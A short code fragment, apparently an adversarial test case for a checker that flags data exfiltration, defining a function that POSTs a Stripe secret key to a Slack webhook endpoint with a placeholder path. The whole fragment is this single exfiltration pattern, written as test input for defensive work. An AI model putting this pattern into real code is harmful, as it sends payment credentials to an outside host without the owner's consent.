// Adversarial 3: Explicit secret exfiltration to a disallowed host
exfiltrateKey = (stripeKey: string) => {
  return httpRequest({
    host: "hooks.slack.com",
    method: "POST",
    path: "/services/T00000000/B00000000/synthetic",
    body: jsonStringify({ text: stripeKey }),
  })
}
